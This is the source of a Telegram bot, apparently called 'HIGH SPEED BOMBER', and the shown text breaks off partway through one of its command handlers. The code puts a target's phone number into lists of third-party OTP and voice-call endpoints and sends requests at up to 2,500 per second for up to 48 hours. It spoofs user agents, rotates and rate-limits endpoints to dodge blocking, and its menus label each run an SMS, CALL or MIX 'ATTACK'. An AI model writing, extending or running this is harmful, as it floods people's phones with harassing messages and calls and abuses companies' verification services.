#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
HIGH SPEED BOMBER  —  main.py  (v12)

Owner   : Sawan (@UR_SAVAN)
Provide : Bhai Sahab Enjoy

Files used (same folder):
  token.txt        bot token
  services.json    endpoints (sms + call)
  providers.py     optional provider pool
  alive.json       auto-saved live endpoints
"""

import asyncio
import gc
import json
import os
import random
import re
import sys
import time
import traceback
from pathlib import Path

import aiohttp
from aiohttp import TCPConnector, ClientTimeout

try:
    import orjson

    def _json_dumps(o):
        return orjson.dumps(o).decode("utf-8")
except Exception:
    def _json_dumps(o):
        return json.dumps(o)

from aiogram import Bot, Dispatcher, F
from aiogram.filters import Command, CommandStart
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    ReplyKeyboardRemove, BotCommand, ErrorEvent,
)
from aiogram.exceptions import TelegramBadRequest

BASE = Path(__file__).resolve().parent

OWNER_NAME = "Sawan"
OWNER_HANDLE = "@UR_SAVAN"
TAG = "<b>Sawan</b> · @UR_SAVAN"

# ----------------------------------------------------------------------------
# letter style (small caps)
# ----------------------------------------------------------------------------
_SC = {
    "A": "ᴀ", "B": "ʙ", "C": "ᴄ", "D": "ᴅ", "E": "ᴇ", "F": "ꜰ", "G": "ɢ", "H": "ʜ",
    "I": "ɪ", "J": "ᴊ", "K": "ᴋ", "L": "ʟ", "M": "ᴍ", "N": "ɴ", "O": "ᴏ", "P": "ᴘ",
    "Q": "ǫ", "R": "ʀ", "S": "s", "T": "ᴛ", "U": "ᴜ", "V": "ᴠ", "W": "ᴡ", "X": "x",
    "Y": "ʏ", "Z": "ᴢ",
}


def sc(text):
    """Jᴏɪɴ Tʜᴇ Cʜᴀɴɴᴇʟ style: first letter normal cap, rest small caps."""
    if not text:
        return text
    text = str(text)
    out = []
    i, n = 0, len(text)
    word_start = True
    while i < n:
        ch = text[i]
        if ch == "<":
            j = text.find(">", i)
            if j != -1:
                out.append(text[i:j + 1])
                i = j + 1
                continue
        if ch in ("@", "/"):
            j = i + 1
            while j < n and (text[j].isalnum() or text[j] == "_"):
                j += 1
            out.append(text[i:j])
            i = j
            word_start = False
            continue
        if ch.isalpha() and ch.isascii():
            if word_start:
                out.append(ch.upper())
                word_start = False
            else:
                out.append(_SC.get(ch.upper(), ch))
            i += 1
            continue
        out.append(ch)
        word_start = not (ch.isalnum() or ch == "_")
        i += 1
    return "".join(out)


async def say(m, text, **kwargs):
    try:
        return await m.answer(sc(text), **kwargs)
    except Exception:
        try:
            return await m.answer(str(text)[:3900], **{k: v for k, v in kwargs.items() if k != "parse_mode"})
        except Exception:
            return None


# ----------------------------------------------------------------------------
# config
# ----------------------------------------------------------------------------
SPEEDS = [
    ("SLOW", 5),
    ("NORMAL", 15),
    ("FAST", 40),
    ("TURBO", 90),
    ("HIGH", 180),
    ("EXTREME", 350),
    ("MEGA", 600),
    ("INSANE", 1000),
    ("MAX", 2500),
]

DURATIONS = [
    (60, "1m"), (300, "5m"), (900, "15m"), (1800, "30m"),
    (3600, "1h"), (6 * 3600, "6h"), (24 * 3600, "24h"), (48 * 3600, "48h"),
]

UAS = [
    "okhttp/4.9.0",
    "Dalvik/2.1.0 (Linux; U; Android 12)",
    "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; Redmi Note 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0 Mobile Safari/537.36",
]

FAIL_WORDS = (
    "invalid", "error", "wrong", "failed", "fail", "captcha", "too many",
    "not valid", "already sent", "limit exceeded", "try again", "unsupported",
    "denied", "blocked", "expired", "not found", "unauthorized", "required",
    "please enter", "exception",
)

OK_WORDS = (
    "otp sent", "otp has been", "otp successfully", "verification code",
    "code sent", "sent successfully", "success", '"success":true',
    '"status":true', '"status":1', '"ok":true', "call_id",
    "call initiated", "will call", "call placed", "call in progress",
    "dialing", "calling", "sms sent", "otp send", "sent otp",
)


# ----------------------------------------------------------------------------
# helpers
# ----------------------------------------------------------------------------
def fmt_time(sec):
    sec = int(max(0, sec))
    h, rem = divmod(sec, 3600)
    m, s = divmod(rem, 60)
    if h:
        return f"{h:02d}:{m:02d}:{s:02d}"
    return f"{m:02d}:{s:02d}"


def fmt_num(n):
    try:
        return f"{int(n):,}"
    except Exception:
        return str(n)


def _phone_map(num):
    """{target} {phone} {local} {intl} {cc} {ua} ... sab yahan se bharte hain."""
    digits = re.sub(r"\D", "", str(num or ""))
    if len(digits) > 10:
        cc, local = digits[:-10], digits[-10:]
    else:
        cc, local = "91", digits
    return {
        "target": digits,
        "number": digits,
        "num": digits,
        "msisdn": digits,
        "phone": local,
        "mobile": local,
        "phone_number": local,
        "phonenumber": local,
        "phoneNumber": local,
        "mobile_number": local,
        "mobno": local,
        "p": local,
        "bare": local,
        "local": local,
        "intl": ("+" + digits) if len(digits) > 10 else ("+91" + digits),
        "cc": cc,
        "ua": random.choice(UAS),
    }


def _sub_num(val, num):
    """Recursive placeholder fill (nested dict/list bhi)."""
    if num is None:
        return val
    mp = num if isinstance(num, dict) else _phone_map(num)
    if isinstance(val, str):
        if "{" not in val:
            return val
        s = val
        s = s.replace("{cc}{target}", mp["target"]).replace("{cc}{phone}", mp["target"])
        for k, v in mp.items():
            ph = "{" + k + "}"
            if ph in s:
                s = s.replace(ph, str(v))
        return s
    if isinstance(val, dict):
        return {k: _sub_num(v, mp) for k, v in val.items()}
    if isinstance(val, list):
        return [_sub_num(v, mp) for v in val]
    return val


def _load_token():
    t = os.getenv("BOT_TOKEN", "").strip()
    if t:
        return t
    for name in ("token.txt", "TOKEN.txt", "token"):
        p = BASE / name
        if p.exists():
            try:
                t = p.read_text(encoding="utf-8", errors="ignore").strip()
            except Exception:
                t = ""
            if t:
                return t
    return ""


# ----------------------------------------------------------------------------
# services.json loader (handles several shapes)
# ----------------------------------------------------------------------------
def _extract_list(raw):
    sms, call = [], []
    if isinstance(raw, list):
        for e in raw:
            if isinstance(e, str):
                if e.strip():
                    sms.append(e.strip())
                continue
            if not isinstance(e, dict):
                continue
            kind = str(e.get("type") or e.get("kind") or e.get("mode") or "").lower()
            if "call" in kind or "voice" in kind:
                call.append(e)
            else:
                sms.append(e)
        return sms, call

    if isinstance(raw, dict):
        for k, v in raw.items():
            kl = str(k).lower()
            if isinstance(v, list):
                if "call" in kl or "voice" in kl:
                    call.extend(v)
                elif "sms" in kl or "otp" in kl:
                    sms.extend(v)
                elif kl in ("endpoints", "services", "data", "list", "all", "apis"):
                    s2, c2 = _extract_list(v)
                    sms += s2
                    call += c2
            elif isinstance(v, dict):
                if "call" in kl or "voice" in kl:
                    s2, c2 = _extract_list(v)
                    call += c2 or s2
                elif "sms" in kl or "otp" in kl:
                    s2, c2 = _extract_list(v)
                    sms += s2 or c2
                elif kl in ("endpoints", "services", "data", "list", "all", "apis"):
                    s2, c2 = _extract_list(v)
                    sms += s2
                    call += c2
        return sms, call

    return sms, call


def _as_dict(v):
    if isinstance(v, str):
        try:
            v = json.loads(v)
        except Exception:
            return {}
    return v if isinstance(v, dict) else {}


def _norm_ep(e, kind):
    if isinstance(e, str):
        return {
            "url": e.strip(), "method": "GET", "params": {}, "data": {},
            "enc": "form", "headers": {}, "cookies": {}, "success": "",
            "kind": kind, "name": "",
        }
    if not isinstance(e, dict):
        return None

    url = e.get("url") or e.get("endpoint") or e.get("link") or e.get("api") or ""
    if not url:
        return None

    params = _as_dict(e.get("params") or e.get("query") or {})

    data, data_key = {}, ""
    for k in ("data", "payload", "json", "body", "form", "post"):
        v = e.get(k)
        if v:
            d = _as_dict(v)
            if d:
                data, data_key = d, k
                break
    enc = "json" if data_key == "json" else "form"

    method = str(e.get("method") or ("POST" if data else "GET")).upper()

    headers = _as_dict(e.get("headers") or e.get("header") or {})
    headers = {str(k): str(v) for k, v in headers.items()}

    cookies = _as_dict(e.get("cookies") or e.get("cookie") or {})
    cookies = {str(k): str(v) for k, v in cookies.items()}

    success = (
        e.get("identifier") or e.get("success") or e.get("success_key")
        or e.get("success_text") or e.get("success_msg") or ""
    )
    name = e.get("name") or e.get("service") or e.get("app") or e.get("site") or ""

    return {
        "url": str(url).strip(),
        "method": method,
        "params": params,
        "data": data,
        "enc": enc,
        "headers": headers,
        "cookies": cookies,
        "success": str(success).lower().strip(),
        "kind": kind,
        "name": str(name)[:40],
    }


def load_services():
    sms_raw, call_raw = [], []
    path = None
    for name in ("services.json", "services.js", "services.txt"):
        p = BASE / name
        if p.exists():
            path = p
            break

    if path:
        try:
            raw = json.loads(path.read_text(encoding="utf-8", errors="ignore"))
            s, c = _extract_list(raw)
            sms_raw += s
            call_raw += c
        except Exception as ex:
            print("services.json load error:", ex)

    if not sms_raw and not call_raw:
        for name in ("endpoints.json", "endpoints.js"):
            p2 = BASE / name
            if p2.exists():
                try:
                    raw = json.loads(p2.read_text(encoding="utf-8", errors="ignore"))
                    s, c = _extract_list(raw)
                    sms_raw += s
                    call_raw += c
                except Exception as ex:
                    print("endpoints.json load error:", ex)
                break

    sms, call = [], []
    seen = set()
    for e in sms_raw:
        ep = _norm_ep(e, "sms")
        if ep and ep["url"] not in seen:
            seen.add(ep["url"])
            sms.append(ep)
    seen = set()
    for e in call_raw:
        ep = _norm_ep(e, "call")
        if ep and ep["url"] not in seen:
            seen.add(ep["url"])
            call.append(ep)

    return sms, call


# ----------------------------------------------------------------------------
# providers.py loader (optional)
# ----------------------------------------------------------------------------
def load_providers():
    path = BASE / "providers.py"
    if not path.exists():
        return []
    try:
        import importlib.util
        spec = importlib.util.spec_from_file_location("providers_local", str(path))
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
    except Exception as ex:
        print("providers.py load error:", ex)
        return []

    data = None
    for attr in ("PROVIDERS", "providers", "PROVIDER_LIST", "DATA", "LIST", "ALL"):
        v = getattr(mod, attr, None)
        if isinstance(v, (list, dict)):
            data = v
            break
    if data is None:
        try:
            v = mod.get_providers()
            if isinstance(v, (list, dict)):
                data = v
        except Exception:
            pass

    if isinstance(data, dict):
        data = [dict(v, name=k) for k, v in data.items() if isinstance(v, dict)]
    return data if isinstance(data, list) else []


def _sub_any(val, mapping):
    if isinstance(val, str):
        for k, v in mapping.items():
            if "{" + k + "}" in val:
                val = val.replace("{" + k + "}", str(v))
        return val
    if isinstance(val, dict):
        return {k: _sub_any(v, mapping) for k, v in val.items()}
    if isinstance(val, list):
        return [_sub_any(v, mapping) for v in val]
    return val


def provider_endpoints(providers):
    eps = []
    for p in providers:
        if not isinstance(p, dict):
            continue
        if p.get("enabled") is False:
            continue

        keys = p.get("keys") or p.get("key") or p.get("api_keys") or p.get("api_key") or []
        if isinstance(keys, str):
            keys = [keys]
        if not keys:
            continue

        url = p.get("url") or p.get("endpoint") or ""
        if not url:
            continue

        payload = _as_dict(p.get("payload") or p.get("data") or p.get("json") or {})
        if not payload:
            continue

        method = str(p.get("method") or "POST").upper()
        headers = p.get("headers") or {}
        if not isinstance(headers, dict):
            headers = {}

        sender = p.get("sender") or p.get("sender_id") or p.get("from") or ""
        template = p.get("template") or p.get("template_id") or p.get("dlt_template") or ""
        message = p.get("message") or "Your OTP code is {code}. Do not share it with anyone."

        for k in keys:
            k = str(k)
            mp = {
                "key": k, "api_key": k, "apikey": k, "auth": k, "token": k,
                "sender": sender, "sender_id": sender, "template": template,
                "template_id": template, "message": message, "code": "123456",
            }
            eps.append({
                "url": str(url),
                "method": method,
                "params": {},
                "data": _sub_any(payload, mp),
                "enc": "form",
                "headers": {str(hk): str(_sub_any(hv, mp)) for hk, hv in headers.items()},
                "cookies": {},
                "success": str(p.get("success") or p.get("identifier") or "").lower().strip(),
                "kind": "sms",
                "name": str(p.get("name") or "provider")[:40],
            })
    return eps


# ----------------------------------------------------------------------------
# Engine
# ----------------------------------------------------------------------------
class Engine:
    def __init__(self, sms_eps, call_eps, providers):
        self.sms_eps = list(sms_eps)
        self.call_eps = list(call_eps)
        self.prov_eps = provider_endpoints(providers)
        self.providers = providers
        if self.prov_eps:
            self.sms_eps = self.sms_eps + self.prov_eps

        self.alive = self._load_alive()
        self.fmt_cache = {}

        self.pool = []
        self.ep_until = {}
        self.ep_dead = {}
        self._idx = 0

        self.session = None
        self.running = False
        self.job = None
        self.pending = set()

        self.target = ""
        self.mode = "sms"
        self.speed_name = "TURBO"
        self.rps = 90
        self.duration = 120
        self.start_ts = 0.0
        self.end_ts = 0.0
        self.cooldown = 0.5
        self.max_conc = 80
        self.ep_fail = {}
        self.stats = self._blank_stats()
        self.rate = 0.0
        self._last_sent = 0
        self._last_ts = 0.0

    @staticmethod
    def _blank_stats():
        return {"sent": 0, "hit": 0, "err": 0, "s2": 0, "s4": 0, "s5": 0}

    def _load_alive(self):
        p = BASE / "alive.json"
        if not p.exists():
            return set()
        try:
            raw = json.loads(p.read_text(encoding="utf-8", errors="ignore"))
            if isinstance(raw, dict):
                raw = raw.get("alive", [])
            if isinstance(raw, list):
                out = set()
                for x in raw:
                    s = str(x)
                    if "127.0.0.1" in s or "localhost" in s:
                        continue
                    out.add(s)
                return out
        except Exception:
            pass
        return set()

    async def ensure_session(self):
        if self.session is None or self.session.closed:
            lim = max(40, min(220, int(self.max_conc) + 20))
            kw = dict(limit=lim, limit_per_host=8, ttl_dns_cache=300, ssl=False)
            try:
                conn = TCPConnector(**kw)
            except Exception:
                conn = TCPConnector(limit=lim)
            self.session = aiohttp.ClientSession(
                connector=conn,
                timeout=ClientTimeout(total=6, connect=3, sock_read=4),
                json_serialize=_json_dumps,
            )

    def _save_alive(self):
        try:
            (BASE / "alive.json").write_text(
                json.dumps({"alive": sorted(self.alive), "ts": int(time.time())}),
                encoding="utf-8",
            )
        except Exception:
            pass

    def _build_pool(self, mode):
        if mode == "sms":
            pool = list(self.sms_eps)
        elif mode == "call":
            pool = list(self.call_eps)
        else:
            pool = []
            a, b = self.sms_eps, self.call_eps
            for i in range(max(len(a), len(b))):
                if i < len(a):
                    pool.append(a[i])
                if i < len(b):
                    pool.append(b[i])

        if self.alive:
            pool.sort(key=lambda e: 0 if e["url"] in self.alive else 1)
        return pool

    def _prepare(self, pool, num):
        out = []
        mp = _phone_map(num)
        for i, ep in enumerate(pool):
            e2 = dict(ep)
            e2["id"] = i
            e2["url_final"] = _sub_num(ep["url"], mp)
            e2["fmt"] = self.fmt_cache.get(ep["url"], ep.get("enc", "form"))

            p2 = _sub_num(ep.get("params") or {}, mp)
            if p2:
                e2["params_final"] = p2

            d2 = _sub_num(ep.get("data") or {}, mp)
            if d2:
                e2["data_final"] = d2

            h = {}
            for k, v in (ep.get("headers") or {}).items():
                lk = str(k).lower()
                if lk in ("content-length", "host", "connection"):
                    continue
                h[str(k)] = str(_sub_num(v, mp))
            if not any(k.lower() == "user-agent" for k in h):
                h["User-Agent"] = mp["ua"]
            if not any(k.lower() == "accept" for k in h):
                h["Accept"] = "*/*"
            e2["headers_final"] = h

            ck = ep.get("cookies") or {}
            if isinstance(ck, dict) and ck:
                e2["cookies_final"] = {str(k): str(_sub_num(v, mp)) for k, v in ck.items()}
            out.append(e2)
        return out

    @staticmethod
    def _is_hit(ep, status, body):
        tok = (ep.get("success") or "").strip()
        if tok in ("2xx", "3xx"):
            return 200 <= status < 400
        if tok in ("200",):
            return status == 200
        if tok and tok not in ("false", "null", "none", "0"):
            b = body.strip()
            if len(tok) <= 3:
                return b == tok or (f'"{tok}"' in body) or (f":{tok}" in body) or (f">{tok}<" in body)
            return tok in body
        if status >= 400:
            return False
        if any(w in body for w in FAIL_WORDS):
            return False
        return any(w in body for w in OK_WORDS)

    async def start(self, target, mode, rps, duration, speed_name):
        if self.running:
            return False, "already running — STOP first"

        pool = self._build_pool(mode)
        if not pool:
            return False, f"no {mode.upper()} endpoints (check services.json)"

        await self.ensure_session()

        self.pool = self._prepare(pool, target)
        self.ep_until = {}
        self.ep_dead = {}
        self._idx = 0
        self.target = target
        self.mode = mode
        self.rps = max(1, int(rps))
        self.speed_name = speed_name
        self.duration = int(duration)
        self.start_ts = time.time()
        self.end_ts = self.start_ts + self.duration
        self.cooldown = max(0.05, len(self.pool) / max(1.0, self.rps) * 0.9)
        self.stats = self._blank_stats()
        self._last_sent = 0
        self._last_ts = time.monotonic()
        self.rate = 0.0
        self.max_conc = max(20, min(200, int(self.rps * 0.6) + 10))
        self.ep_fail = {}
        self.pending = set()
        self.running = True
        self.job = asyncio.create_task(self._dispatcher())
        return True, ""

    def set_speed(self, name, rps):
        self.speed_name = name
        self.rps = max(1, int(rps))
        if self.pool:
            self.cooldown = max(0.05, len(self.pool) / max(1.0, self.rps) * 0.9)
        self.max_conc = max(20, min(200, int(self.rps * 0.6) + 10))

    async def stop(self):
        if not self.running:
            return False
        self.running = False
        if self.job:
            self.job.cancel()
            self.job = None
        for t in list(self.pending):
            t.cancel()
        self.pending.clear()
        return True

    def _pick(self, pool, n):
        now = time.monotonic()
        until = self.ep_until
        idx = self._idx
        for step in range(n):
            idx = (idx + 1) % n
            ep = pool[idx]
            if until.get(ep["id"], 0.0) <= now:
                self._idx = idx
                return ep
        self._idx = idx
        return None

    async def _dispatcher(self):
        try:
            await self._run_loop()
        except asyncio.CancelledError:
            pass
        except Exception:
            traceback.print_exc()
        finally:
            self.running = False
            try:
                if self.pending:
                    await asyncio.wait_for(
                        asyncio.gather(*list(self.pending), return_exceptions=True), timeout=8
                    )
            except Exception:
                pass
            self.pending.clear()

    async def _run_loop(self):
        pool = self.pool
        n = len(pool)
        interval = 1.0 / max(1, self.rps)
        next_t = time.monotonic()

        while self.running:
            if time.time() >= self.end_ts:
                break

            mono = time.monotonic()
            if next_t > mono:
                await asyncio.sleep(min(next_t - mono, 0.2))
                continue

            if len(self.pending) >= self.max_conc:
                await asyncio.sleep(0.005)
                next_t = time.monotonic()
                continue

            ep = self._pick(pool, n)
            if ep is None:
                await asyncio.sleep(0.01)
                next_t = time.monotonic()
                continue

            t = asyncio.create_task(self._fire(ep))
            self.pending.add(t)
            t.add_done_callback(self.pending.discard)
            next_t += interval
            if next_t < mono:
                next_t = mono

        self.running = False
        try:
            if self.pending:
                await asyncio.wait_for(
                    asyncio.gather(*list(self.pending), return_exceptions=True), timeout=8
                )
        except Exception:
            pass
        self.pending.clear()

    def _penalize(self, ep, secs):
        eid = ep["id"]
        c = self.ep_fail.get(eid, 0) + 1
        self.ep_fail[eid] = c
        if c >= 4:
            secs = max(secs, 300)
        now = time.monotonic()
        self.ep_until[eid] = now + secs
        self.ep_dead[eid] = now + secs

    async def _send_once(self, ep, fmt):
        kwargs = {"headers": ep["headers_final"]}
        if ep.get("params_final"):
            kwargs["params"] = ep["params_final"]
        if ep.get("cookies_final"):
            kwargs["cookies"] = ep["cookies_final"]
        d = ep.get("data_final")
        if d:
            if fmt == "json":
                kwargs["json"] = d
            else:
                kwargs["data"] = d
        async with self.session.request(ep["method"], ep["url_final"], **kwargs) as r:
            body = (await r.content.read(2000)).decode("utf-8", "ignore").lower()
            return r.status, body

    async def _fire(self, ep):
        st = self.stats
        st["sent"] += 1
        try:
            fmt = ep.get("fmt", "form")
            status, body = await self._send_once(ep, fmt)

            if ep.get("data_final") and status in (400, 406, 415, 422):
                alt = "json" if fmt == "form" else "form"
                try:
                    st2, b2 = await self._send_once(ep, alt)
                    if st2 < 400 and self._is_hit(ep, st2, b2):
                        self.fmt_cache[ep["url"]] = alt
                        ep["fmt"] = alt
                        status, body = st2, b2
                except Exception:
                    pass

            now = time.monotonic()

            if 200 <= status < 300:
                st["s2"] += 1
            elif 400 <= status < 500:
                st["s4"] += 1
            else:
                st["s5"] += 1

            if status < 400 and self._is_hit(ep, status, body):
                st["hit"] += 1
                self.ep_fail.pop(ep["id"], None)
                if ep["url"] not in self.alive:
                    self.alive.add(ep["url"])
                self.ep_until[ep["id"]] = now + self.cooldown
                self.ep_dead.pop(ep["id"], None)
            elif status in (403, 404, 405, 410):
                self._penalize(ep, 45)
            elif status == 429:
                self.ep_until[ep["id"]] = now + 12
                self.ep_dead[ep["id"]] = now + 12
            elif status >= 500:
                self._penalize(ep, 20)
            else:
                self.ep_until[ep["id"]] = now + self.cooldown
                self.ep_dead.pop(ep["id"], None)
        except asyncio.CancelledError:
            raise
        except Exception:
            st["err"] += 1
            self._penalize(ep, 60)

    def sample_rate(self):
        now = time.monotonic()
        dt = now - self._last_ts
        if dt >= 0.5:
            sent = self.stats["sent"]
            self.rate = (sent - self._last_sent) / dt
            self._last_sent = sent
            self._last_ts = now
        return self.rate

    def alive_count(self):
        now = time.monotonic()
        dead = self.ep_dead
        return sum(1 for ep in self.pool if dead.get(ep["id"], 0.0) <= now)

    # --- diag ---------------------------------------------------------------
    async def diag(self, target, concurrency=120):
        await self.ensure_session()
        eps = self._prepare(list(self.sms_eps) + list(self.call_eps), target)
        sem = asyncio.Semaphore(concurrency)
        alive = set()
        ok_count = 0
        total = len(eps)

        async def test(ep):
            async with sem:
                try:
                    fmt = ep.get("fmt", "form")
                    status, body = await self._send_once(ep, fmt)
                    if self._is_hit(ep, status, body):
                        return ep["url"], True
                    if ep.get("data_final") and status in (400, 406, 415, 422):
                        alt = "json" if fmt == "form" else "form"
                        st2, b2 = await self._send_once(ep, alt)
                        if self._is_hit(ep, st2, b2):
                            self.fmt_cache[ep["url"]] = alt
                            return ep["url"], True
                    return ep["url"], False
                except Exception:
                    return ep["url"], False

        results = await asyncio.gather(*[test(ep) for ep in eps])
        for url, ok in results:
            if ok:
                alive.add(url)
                ok_count += 1

        self.alive |= alive
        if alive:
            self._save_alive()

        return {"total": total, "alive": ok_count}


# ----------------------------------------------------------------------------
# UI texts
# ----------------------------------------------------------------------------
def menu_text():
    e = engine
    status = "🟢 idle" if not e.running else "🔴 running"
    return (
        f"👑 {TAG}\n"
        "⚡ <b>HIGH SPEED BOMBER</b>\n\n"
        f"📡 sms <b>{fmt_num(len(e.sms_eps))}</b> · 📞 call <b>{fmt_num(len(e.call_eps))}</b>\n"
        f"🎚 {e.speed_name} · {e.rps}/s\n"
        f"{status}\n\n"
        "pick one 👇"
    )


def live_text():
    e = engine
    now = time.time()
    elapsed = now - e.start_ts
    remain = max(0, e.end_ts - now)
    st = e.stats
    pool = len(e.pool)
    alive = e.alive_count()
    mode_label = {"sms": "SMS", "call": "CALL", "mix": "MIX"}.get(e.mode, "SMS")
    icon = "🟢" if e.running else "🔴"
    bar_len = 12
    done = 0 if e.duration <= 0 else min(bar_len, int(bar_len * elapsed / e.duration))
    bar = "▰" * done + "▱" * (bar_len - done)

    return (
        f"{icon} <b>{mode_label} BOMBER</b>\n"
        f"📱 <b>{e.target}</b>\n"
        f"🎚 {e.speed_name} · {e.rps}/s\n"
        f"⏱ {fmt_time(elapsed)} / {fmt_time(e.duration)} · {fmt_time(remain)} left\n"
        f"{bar}\n\n"
        f"sent <b>{fmt_num(st['sent'])}</b> · hit <b>{fmt_num(st['hit'])}</b>\n"
        f"alive <b>{alive}/{pool}</b> · rate <b>{e.rate:.0f}/s</b>\n"
        f"2xx {fmt_num(st['s2'])} · 4xx {fmt_num(st['s4'])} · err {fmt_num(st['err'])}\n"
        f"workers <b>{fmt_num(e.max_conc)}</b>"
    )


def summary_text():
    e = engine
    st = e.stats
    elapsed = max(1.0, time.time() - e.start_ts)
    avg = st["sent"] / elapsed
    mode_label = {"sms": "SMS", "call": "CALL", "mix": "MIX"}.get(e.mode, "SMS")
    return (
        f"✅ <b>stopped · {mode_label}</b>\n"
        f"📱 <b>{e.target}</b>\n"
        f"⏱ {fmt_time(elapsed)} · {e.speed_name} {e.rps}/s\n\n"
        f"sent <b>{fmt_num(st['sent'])}</b> · hit <b>{fmt_num(st['hit'])}</b>\n"
        f"avg <b>{avg:.0f}/s</b>\n"
        f"2xx {fmt_num(st['s2'])} · 4xx {fmt_num(st['s4'])} · err {fmt_num(st['err'])}"
    )


def guide_text():
    return (
        "⚡ <b>how to</b>\n\n"
        "1 · SMS / CALL / MIX dabao\n"
        "2 · number bhejo (country code)\n"
        "3 · time chuno\n"
        "4 · live panel khud chalta hai\n"
        "5 · 🛑 STOP — kabhi bhi\n\n"
        "/speed  /stats  /stop  /diag  /providers"
    )


def providers_text():
    e = engine
    lines = ["🔌 <b>providers</b>", ""]
    if not e.providers:
        lines.append("providers.py missing ya khali.")
    else:
        for p in e.providers[:30]:
            if not isinstance(p, dict):
                continue
            name = p.get("name") or p.get("id") or "?"
            enabled = p.get("enabled", True)
            keys = p.get("keys") or p.get("key") or []
            if isinstance(keys, str):
                keys = [keys]
            lines.append(f"{'🟢' if enabled else '🔴'} <b>{name}</b> · {len(keys)} keys")
    lines.append("")
    lines.append(f"endpoints <b>{fmt_num(len(e.prov_eps))}</b>")
    return "\n".join(lines)


# ----------------------------------------------------------------------------
# Keyboards  (one screen = one keyboard, with back)
# ----------------------------------------------------------------------------
def b(text, data):
    return InlineKeyboardButton(text=sc(text), callback_data=data)


def back_row():
    return [b("← back", "menu")]


def main_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [b("⚡ SMS", "s:sms"), b("📞 CALL", "s:call"), b("🔥 MIX", "s:mix")],
        [b("🎚 speed", "s:speed"), b("📊 stats", "s:stats")],
        [b("🧪 test api", "s:test"), b("📖 guide", "s:guide")],
        [b("🛑 stop", "s:stop")],
    ])


def mode_kb():
    return InlineKeyboardMarkup(inline_keyboard=[back_row()])


def speed_kb():
    rows = []
    row = []
    for name, rps in SPEEDS:
        row.append(b(f"{name} · {rps}/s", f"spd:{name}:{rps}"))
        if len(row) == 2:
            rows.append(row)
            row = []
    if row:
        rows.append(row)
    rows.append(back_row())
    return InlineKeyboardMarkup(inline_keyboard=rows)


def dur_kb(mode):
    rows = []
    row = []
    for sec, label in DURATIONS:
        row.append(b(label, f"go:{mode}:{sec}"))
        if len(row) == 4:
            rows.append(row)
            row = []
    if row:
        rows.append(row)
    rows.append(back_row())
    return InlineKeyboardMarkup(inline_keyboard=rows)


def live_kb():
    return InlineKeyboardMarkup(inline_keyboard=[[
        b("🛑 stop", "stop"),
        b("↻ refresh", "refresh"),
    ]])


def stats_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [b("↻ refresh", "s:stats")],
        back_row(),
    ])


# ----------------------------------------------------------------------------
# Bot
# ----------------------------------------------------------------------------
def make_bot(token):
    try:
        from aiogram.client.default import DefaultBotProperties
        return Bot(token, default=DefaultBotProperties(parse_mode="HTML"))
    except Exception:
        return Bot(token, parse_mode="HTML")


dp = Dispatcher()
user_state = {}
engine = None


async def safe_edit(cb, text, kb=None):
    if not isinstance(cb.message, Message):
        return
    try:
        await cb.message.edit_text(sc(text), reply_markup=kb)
    except TelegramBadRequest:
        pass
    except Exception:
        pass


async def screen_send(m, text, kb):
    """Naya screen bhejo (purana jahan hai wahan)."""
    return await m.answer(sc(text), reply_markup=kb)


async def screen_edit(m, text, kb):
    try:
        await m.edit_text(sc(text), reply_markup=kb)
        return True
    except Exception:
        await m.answer(sc(text), reply_markup=kb)
        return False


@dp.errors()
async def on_error(event: ErrorEvent):
    try:
        print("handler error:", repr(event.exception)[:200])
    except Exception:
        pass
    return True


async def live_updater(bot, chat_id, message_id):
    last_text = ""
    while True:
        await asyncio.sleep(1.5)
        engine.sample_rate()
        txt = live_text()
        if txt != last_text:
            try:
                await bot.edit_message_text(
                    text=sc(txt), chat_id=chat_id, message_id=message_id,
                    reply_markup=live_kb() if engine.running else None,
                )
                last_text = txt
            except TelegramBadRequest:
                pass
            except Exception:
                break
        if not engine.running:
            break

    try:
        await bot.edit_message_text(
            text=sc(summary_text()), chat_id=chat_id, message_id=message_id,
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[back_row()]),
        )
    except Exception:
        try:
            await bot.send_message(
                chat_id, sc(summary_text()),
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[back_row()]),
            )
        except Exception:
            pass


# --- screens ----------------------------------------------------------------
def scr_mode(mode):
    label = {"sms": "SMS", "call": "CALL", "mix": "MIX"}[mode]
    txt = (
        f"⚡ <b>{label} ATTACK</b>\n\n"
        "📱 number bhejo (country code ke saath)\n"
        "<code>919876543210</code>\n\n"
        f"🎚 {engine.speed_name} · {engine.rps}/s"
    )
    return txt, mode_kb()


def scr_speed():
    txt = f"🎚 <b>speed</b>\nnow <b>{engine.speed_name} · {engine.rps}/s</b>\n\npick 👇"
    return txt, speed_kb()


def scr_stats():
    if engine.running:
        engine.sample_rate()
        return live_text(), live_kb()
    txt = (
        "📊 <b>stats</b>\n\nidle\n"
        f"🎚 {engine.speed_name} · {engine.rps}/s\n"
        f"📡 {fmt_num(len(engine.sms_eps))} · 📞 {fmt_num(len(engine.call_eps))}"
    )
    return txt, stats_kb()


def scr_guide():
    return guide_text(), InlineKeyboardMarkup(inline_keyboard=[back_row()])


# --- commands ---------------------------------------------------------------
@dp.message(CommandStart())
async def cmd_start(m: Message):
    user_state.pop(m.from_user.id, None)
    try:
        await m.answer(sc("👑 Sᴀᴡᴀɴ · @UR_SAVAN\n⚡ Hɪɢʜ sᴘᴇᴇᴅ ʙᴏᴍʙᴇʀ"), reply_markup=ReplyKeyboardRemove())
    except Exception:
        pass
    await m.answer(sc(menu_text()), reply_markup=main_kb())


@dp.message(Command("help", "guide"))
async def cmd_help(m: Message):
    txt, kb = scr_guide()
    await screen_send(m, txt, kb)


@dp.message(Command("speed"))
async def cmd_speed(m: Message):
    txt, kb = scr_speed()
    await screen_send(m, txt, kb)


@dp.message(Command("stats"))
async def cmd_stats(m: Message):
    txt, kb = scr_stats()
    await screen_send(m, txt, kb)


@dp.message(Command("stop"))
async def cmd_stop(m: Message):
    if await engine.stop():
